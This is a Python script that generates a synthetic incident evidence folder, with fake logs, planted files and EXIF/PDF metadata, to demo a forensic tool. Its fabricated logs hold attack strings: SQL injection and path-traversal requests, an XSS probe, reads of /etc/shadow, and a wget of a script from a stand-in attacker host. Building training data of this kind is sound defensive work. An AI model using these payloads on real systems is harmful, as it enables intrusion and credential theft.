#!/usr/bin/env python3
"""Create a synthetic evidence folder (fake incident) to demo Forensic Investigator.
All data is fabricated: documentation-range IPs (203.0.113.x), fake users, harmless files.
إنشاء بيانات أدلة وهمية للتجربة."""
import base64, os, struct, sys, time, zipfile, datetime as dt

JPEG_B64 = "/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDABALDA4MChAODQ4SERATGCgaGBYWGDEjJR0oOjM9PDkzODdASFxOQERXRTc4UG1RV19iZ2hnPk1xeXBkeFxlZ2P/2wBDARESEhgVGC8aGi9jQjhCY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2NjY2P/wAARCAAQABADASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcICQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRolJicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAAAAECAwQFBgcICQoL/8QAtREAAgECBAQDBAcFBAQAAQJ3AAECAxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLRChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaXmJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq8vP09fb3+Pn6/9oADAMBAAIRAxEAPwCtRRRXsHnH/9k="

def exif_jpeg(jpeg, make, model, software, dto, lat, lon):
    def rat(v):
        return struct.pack("<II", int(v * 1000000), 1000000)
    def dms(x):
        x = abs(x); d = int(x); m = int((x - d) * 60); s = (x - d - m / 60) * 3600
        return struct.pack("<II", d, 1) + struct.pack("<II", m, 1) + rat(s)
    def asc(s): return s.encode() + b"\x00"
    # layout: header(8) IFD0 | strings | ExifIFD | GPS IFD
    ifd0_n = 5; ifd0_size = 2 + ifd0_n * 12 + 4
    data = b""; base = 8 + ifd0_size
    def put(b):
        nonlocal data
        off = base + len(data); data += b + (b"\x00" if len(b) % 2 else b""); return off
    o_make = put(asc(make)); o_model = put(asc(model)); o_sw = put(asc(software)); o_dto = put(asc(dto))
    exif_ifd_off = base + len(data); exif_ifd = struct.pack("<H", 1) + struct.pack("<HHI", 0x9003, 2, len(asc(dto))) + struct.pack("<I", o_dto) + struct.pack("<I", 0)
    data += exif_ifd
    o_lat = base + len(data); data += dms(lat); o_lon = base + len(data); data += dms(lon)
    gps_off = base + len(data)
    gps = struct.pack("<H", 4)
    gps += struct.pack("<HHI4s", 1, 2, 2, b"N\x00\x00\x00" if lat >= 0 else b"S\x00\x00\x00")
    gps += struct.pack("<HHII", 2, 5, 3, o_lat)
    gps += struct.pack("<HHI4s", 3, 2, 2, b"E\x00\x00\x00" if lon >= 0 else b"W\x00\x00\x00")
    gps += struct.pack("<HHII", 4, 5, 3, o_lon) + struct.pack("<I", 0)
    data += gps
    ifd0 = struct.pack("<H", ifd0_n)
    ifd0 += struct.pack("<HHII", 0x010F, 2, len(asc(make)), o_make)
    ifd0 += struct.pack("<HHII", 0x0110, 2, len(asc(model)), o_model)
    ifd0 += struct.pack("<HHII", 0x0131, 2, len(asc(software)), o_sw)
    ifd0 += struct.pack("<HHII", 0x8769, 4, 1, exif_ifd_off)
    ifd0 += struct.pack("<HHII", 0x8825, 4, 1, gps_off) + struct.pack("<I", 0)
    tiff = b"II*\x00" + struct.pack("<I", 8) + ifd0 + data
    app1 = b"Exif\x00\x00" + tiff
    return jpeg[:2] + b"\xff\xe1" + struct.pack(">H", len(app1) + 2) + app1 + jpeg[2:]

def ts(s): return dt.datetime.strptime(s, "%Y-%m-%d %H:%M:%S").replace(tzinfo=dt.timezone.utc).timestamp()
def write(path, content, when, mode=None):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb" if isinstance(content, bytes) else "w") as f: f.write(content)
    t = ts(when); os.utime(path, (t, t))
    if mode: os.chmod(path, mode)

def main(dest="sample_evidence"):
    D = dest
    auth = []
    def a(t, msg): auth.append("%s kali-srv %s" % (t, msg))
    a("Nov 20 02:14:01", "sshd[2201]: Accepted publickey for mina from 198.51.100.10 port 50122 ssh2")
    for i, u in enumerate(["admin", "root", "test", "oracle", "ubuntu", "pi", "admin", "root"]):
        a("Nov 21 03:%02d:%02d" % (10 + i // 3, 5 + i * 7), "sshd[3100]: Failed password for %s%s from 203.0.113.45 port %d ssh2" % ("invalid user " if u not in ("root",) else "", u, 40000 + i))
    a("Nov 21 03:19:40", "sshd[3105]: Invalid user backup from 203.0.113.45 port 40111")
    a("Nov 21 03:21:12", "sshd[3120]: Accepted password for deploy from 203.0.113.45 port 40222 ssh2")
    a("Nov 21 03:21:13", "sshd[3120]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)")
    a("Nov 21 03:23:02", "sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow")
    a("Nov 21 03:24:30", "useradd[3180]: new user: name=svc_update, UID=1002, GID=1002, home=/home/svc_update, shell=/bin/bash")
    a("Nov 21 03:25:44", "sudo:   deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/chmod 777 /tmp/.cache_update.sh")
    a("Nov 21 03:27:10", "sshd[3120]: Received disconnect from 203.0.113.45 port 40222:11: disconnected by user")
    a("Nov 22 09:02:11", "sshd[4001]: Accepted publickey for root from 198.51.100.10 port 50999 ssh2")
    write(D + "/logs/auth.log", "\n".join(auth) + "\n", "2026-11-22 09:05:00")
    web = []
    def w(ip, t, req, st, ua="Mozilla/5.0"):
        web.append('%s - - [%s +0000] "%s" %s 512 "-" "%s"' % (ip, t, req, st, ua))
    w("198.51.100.77", "21/Nov/2026:01:10:00", "GET / HTTP/1.1", 200)
    w("198.51.100.77", "21/Nov/2026:01:10:05", "GET /about.html HTTP/1.1", 200)
    for i, p in enumerate(["/admin", "/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/", "/backup.zip", "/config.php", "/xmlrpc.php", "/server-status", "/old/", "/test/", "/db.sql"]):
        w("203.0.113.45", "21/Nov/2026:03:0%d:%02d" % (i // 10, 10 + i), "GET %s HTTP/1.1" % p, 404 if i > 2 else 403, "Nikto/2.5.0" if i == 0 else "Mozilla/5.0")
    w("203.0.113.45", "21/Nov/2026:03:05:01", "GET /products.php?id=1%27%20OR%201=1-- HTTP/1.1", 500, "sqlmap/1.7")
    w("203.0.113.45", "21/Nov/2026:03:05:09", "GET /products.php?id=1%20UNION%20SELECT%20username,password%20FROM%20users HTTP/1.1", 200, "sqlmap/1.7")
    w("203.0.113.45", "21/Nov/2026:03:06:00", "GET /download.php?file=../../../../etc/passwd HTTP/1.1", 200)
    w("203.0.113.99", "21/Nov/2026:04:40:00", "GET /search?q=<script>alert(1)</script> HTTP/1.1", 200)
    w("198.51.100.77", "21/Nov/2026:09:00:00", "GET /contact.html HTTP/1.1", 200)
    write(D + "/logs/access.log", "\n".join(web) + "\n", "2026-11-22 09:00:00")
    write(D + "/logs/app.log", "2026-11-21 03:22:00 INFO deploy job started by user deploy\n2026-11-21 03:26:15 WARN unexpected outbound connection to 203.0.113.45:4444\n2026-11-21 03:26:20 ERROR job aborted\n", "2026-11-21 03:27:00")
    jpeg = base64.b64decode(JPEG_B64)
    write(D + "/files/holiday.jpg", exif_jpeg(jpeg, "Canon", "EOS 250D", "Adobe Lightroom 6.0", "2026:11:18 16:42:10", 29.9792, 31.1342), "2026-11-19 10:00:00")
    pdf = b"%PDF-1.4\n1 0 obj<< /Type /Catalog >>endobj\n2 0 obj<< /Author (Sara Ahmed) /Creator (Microsoft Word) /Producer (Acrobat Distiller 10) /CreationDate (D:20261015093000Z) /Title (Q3 Budget) >>endobj\ntrailer<< /Info 2 0 R >>\n%%EOF\n"
    write(D + "/files/budget_q3.pdf", pdf, "2026-10-15 09:30:00")
    core = ('<?xml version="1.0"?><cp:coreProperties xmlns:cp="a" xmlns:dc="b" xmlns:dcterms="c"><dc:title>Resignation</dc:title><dc:creator>Omar Khaled</dc:creator>'
            '<cp:lastModifiedBy>deploy</cp:lastModifiedBy><dcterms:created>2026-11-10T08:00:00Z</dcterms:created><dcterms:modified>2026-11-21T03:30:00Z</dcterms:modified></cp:coreProperties>')
    p = D + "/files/memo.docx"; os.makedirs(os.path.dirname(p), exist_ok=True)
    with zipfile.ZipFile(p, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>"); z.writestr("docProps/core.xml", core)
    os.utime(p, (ts("2026-11-21 03:30:00"),) * 2)
    write(D + "/files/invoice.pdf.exe", b"MZ\x90\x00" + b"\x00" * 60 + b"THIS IS A HARMLESS FAKE PE HEADER FOR DEMO", "2026-11-21 03:20:00")
    write(D + "/files/notes.txt", "meeting notes - nothing here\n", "2026-11-18 12:00:00")
    write(D + "/files/photo_copy.jpg", jpeg, "2026-11-19 10:00:00")
    write(D + "/files/vacation.png", b"MZ\x90\x00" + b"\x00" * 40 + b"fake demo bytes, not real", "2026-11-21 03:26:00")
    write(D + "/tmp/.cache_update.sh", "#!/bin/sh\n# DEMO ONLY: harmless placeholder, does nothing\necho demo\n", "2026-11-21 03:25:00", 0o777)
    write(D + "/home/deploy/.bash_history", "ls\ncat /etc/shadow\nwget http://203.0.113.45/x.sh\nchmod 777 /tmp/.cache_update.sh\n", "2026-11-21 03:28:00")
    print("Sample evidence created in:", D)

if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "sample_evidence")
